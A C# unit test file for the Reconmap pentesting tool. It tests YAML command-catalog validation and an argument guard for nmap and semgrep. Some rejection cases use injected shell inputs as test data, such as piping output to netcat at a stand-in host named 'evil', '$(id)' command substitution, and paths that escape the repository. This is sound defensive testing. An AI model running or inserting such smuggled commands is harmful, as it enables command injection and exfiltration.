using Reconmap.Api.Application.Commands;

namespace tests.Application.Services;

public class CommandCatalogTests : IDisposable
{
    private readonly string _dir = Directory.CreateTempSubdirectory("reconmap-catalog-").FullName;

    public void Dispose() => Directory.Delete(_dir, true);

    private const string Valid = """
        id: demo
        name: Demo
        description: A demo tool.
        executable: demo
        targetTypes: [domain]
        deniedArgs: ["--config"]
        usages:
          - id: demo-scan
            description: Scan.
            objectives: [Web scan]
            phase: enumeration
            default: true
            arguments: "--json -o out.json {{{Domain}}}"
            requiredArgs: ["--json"]
            output: { capture: file, file: out.json, parser: genericLlm }
        """;

    private IReadOnlyList<CommandDefinition> LoadFiles(params (string Name, string Yaml)[] files)
    {
        foreach (var (name, yaml) in files) File.WriteAllText(Path.Combine(_dir, name), yaml);
        return CommandCatalog.Load([_dir], name => name is "genericLlm" or "nmap");
    }

    [Fact]
    public void LoadsAllFields()
    {
        var command = Assert.Single(LoadFiles(("demo.yaml", Valid)));

        Assert.Equal("demo", command.Id);
        Assert.Equal(["domain"], command.TargetTypes);
        var usage = Assert.Single(command.Usages);
        Assert.Equal("demo", usage.CommandId);
        Assert.Equal("demo", usage.ExecutablePath);
        Assert.Equal("file", usage.OutputCapturingMode);
        Assert.Equal("out.json", usage.OutputFilename);
        Assert.Equal("genericLlm", usage.OutputParser);
        Assert.Equal(["Web scan"], usage.Objectives);
        Assert.Equal("enumeration", usage.Phase);
        Assert.True(usage.IsDefault);
        Assert.False(usage.Intrusive);
        Assert.Equal(["--json"], usage.RequiredArgs);
    }

    [Fact]
    public void MissingDirectoriesAreSkipped()
    {
        Assert.Empty(CommandCatalog.Load([Path.Combine(_dir, "missing")]));
    }

    [Theory]
    [InlineData("id: demo", "id: other\nid2: x", "invalid YAML")]
    [InlineData("parser: genericLlm", "parser: nope", "unknown parser 'nope'")]
    [InlineData("targetTypes: [domain]", "targetTypes: [planet]", "unknown target type 'planet'")]
    [InlineData("phase: enumeration", "phase: lunch", "unknown phase 'lunch'")]
    [InlineData("requiredArgs: [\"--json\"]", "requiredArgs: [\"--xml\"]", "requires '--xml'")]
    [InlineData("--json -o out.json", "--json --config x -o out.json", "denied argument '--config'")]
    [InlineData("capture: file, file: out.json,", "capture: file,", "captures a file but names none")]
    [InlineData("executable: demo", "executable: \"\"", "has no executable")]
    public void RejectsInvalidDefinitions(string find, string replace, string expectedError)
    {
        var ex = Assert.Throws<CommandCatalogException>(() => LoadFiles(("demo.yaml", Valid.Replace(find, replace))));
        Assert.Contains(ex.Errors, e => e.Contains(expectedError));
    }

    [Fact]
    public void RejectsDuplicateIdsAcrossFiles()
    {
        var ex = Assert.Throws<CommandCatalogException>(() => LoadFiles(("a.yaml", Valid), ("b.yml", Valid)));

        Assert.Contains(ex.Errors, e => e.Contains("duplicate command id 'demo'"));
        Assert.Contains(ex.Errors, e => e.Contains("duplicate usage id 'demo-scan'"));
    }

    [Fact]
    public void ExtraDirectoriesAddCommands()
    {
        var extra = Directory.CreateDirectory(Path.Combine(_dir, "extra")).FullName;
        File.WriteAllText(Path.Combine(extra, "demo.yaml"), Valid);

        var commands = CommandCatalog.Load([CommandCatalog.DefaultDirectory, extra]);

        Assert.Contains(commands, c => c.Id == "demo");
        Assert.Contains(commands, c => c.Id == "nmap");
    }
}

public class ArgumentGuardTests
{
    private static readonly CommandDefinition Nmap = CommandDiscovery.FindById("nmap")!;
    private static readonly CommandUsageDefinition NmapSyn = CommandDiscovery.FindUsageById("nmap-tcp-syn")!;
    private static readonly CommandDefinition Semgrep = CommandDiscovery.FindById("semgrep")!;
    private static readonly CommandUsageDefinition SemgrepAuto = CommandDiscovery.FindUsageById("semgrep-sarif")!;

    private static ArgumentGuard.Result CheckNmap(string args, string target = "example.com", string type = "domain") =>
        ArgumentGuard.Check(Nmap, NmapSyn, args, target, type);

    [Theory]
    [InlineData("-p 80,443 -oX - example.com")]
    [InlineData("-p 80 -oX - https://example.com/a?x=1&y=2", "https://example.com/a?x=1&y=2", "url")] // '&' inside the target
    [InlineData("--script \"http-title,http-headers\" -oX - example.com")]
    public void Accepts(string args, string target = "example.com", string type = "domain")
    {
        Assert.True(CheckNmap(args, target, type).Accepted);
    }

    [Theory]
    [InlineData("-p 80 example.com", "required argument '-oX'")]
    [InlineData("-iL hosts.txt -oX - example.com", "'-iL' is not allowed")]
    [InlineData("--datadir=/tmp -oX - example.com", "'--datadir=/tmp' is not allowed")]
    [InlineData("-oX - other.org", "no longer contain the target")]
    [InlineData("-oX - example.com | nc evil 1", "shell metacharacter '|'")]
    [InlineData("-oX - example.com $(id)", "shell metacharacter '$'")]
    [InlineData("-oX - example.com\nid", "control characters")]
    [InlineData("-oX - {{{Host}}}", "unresolved placeholders")]
    [InlineData("nmap -oX - example.com", "must not repeat the executable")]
    public void Rejects(string args, string reason)
    {
        var result = CheckNmap(args);
        Assert.False(result.Accepted);
        Assert.Contains(reason, result.Reason);
    }

    [Fact]
    public void RejectsOverlongCommandLines()
    {
        var result = CheckNmap("-oX - example.com " + new string('a', ArgumentGuard.MaxCommandLineLength));
        Assert.Contains("longer than", result.Reason);
    }

    [Theory]
    [InlineData("--config=p/owasp-top-ten --sarif -o results.sarif", true)]
    [InlineData("--config=p/python --sarif -o results.sarif src", true)]
    [InlineData("--config=auto --sarif -o results.sarif /etc", false)]
    [InlineData("--config=auto --sarif -o results.sarif ../other", false)]
    [InlineData("--config=/home/runner/rules.yml --sarif -o results.sarif", false)]
    [InlineData("--config=auto --sarif -o out.sarif", false)]
    public void KeepsCodeScannersInsideTheRepository(string args, bool accepted)
    {
        var result = ArgumentGuard.Check(Semgrep, SemgrepAuto, args, "https://github.com/a/b.git", "code_repo");
        Assert.Equal(accepted, result.Accepted);
    }
}
